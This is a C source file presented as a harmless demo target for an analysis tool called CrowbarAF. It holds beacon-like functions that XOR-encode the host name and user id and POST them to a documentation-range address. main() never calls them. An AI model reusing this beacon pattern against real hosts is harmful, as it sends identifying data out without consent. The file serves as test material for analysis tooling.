/*
 * Harmless demo target for CrowbarAF.
 *
 * It imitates the shape of a small beacon so the report has something to show.
 * main() only prints a message: the functions below are compiled but never called.
 * 192.0.2.10 belongs to TEST-NET-1 (RFC 5737), a range reserved for documentation.
 *
 *   gcc -O1 -o demo examples/demo.c
 *   python main.py demo --no-llm --no-db --out demo.state.json
 */
#include <arpa/inet.h>
#include <stdio.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#define DEMO_URL "http://192.0.2.10:8080/checkin"

/* XOR a buffer in place with a one-byte key. */
void encode_buffer(unsigned char *buf, size_t len, unsigned char key)
{
    for (size_t i = 0; i < len; i++)
        buf[i] ^= key;
}

/* Collect the host name and user id. */
int collect_host_info(char *out, size_t size)
{
    char host[128] = {0};

    if (gethostname(host, sizeof(host) - 1) != 0)
        return -1;
    return snprintf(out, size, "host=%s&uid=%d", host, (int)getuid());
}

/* Send the encoded host information to a hard-coded address. */
int send_checkin(void)
{
    char info[256] = {0};
    char request[640];
    struct sockaddr_in addr = {0};
    int len = collect_host_info(info, sizeof(info));
    int fd = socket(AF_INET, SOCK_STREAM, 0);

    if (fd < 0 || len < 0)
        return -1;
    encode_buffer((unsigned char *)info, strlen(info), 0x5a);
    addr.sin_family = AF_INET;
    addr.sin_port = htons(8080);
    inet_pton(AF_INET, "192.0.2.10", &addr.sin_addr);
    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
        len = snprintf(request, sizeof(request),
                       "POST %s HTTP/1.1\r\nHost: 192.0.2.10\r\n\r\n", DEMO_URL);
        send(fd, request, (size_t)len, 0);
        send(fd, info, sizeof(info), 0);
    }
    close(fd);
    return 0;
}

int main(void)
{
    puts("CrowbarAF demo target: nothing to see here.");
    return 0;
}
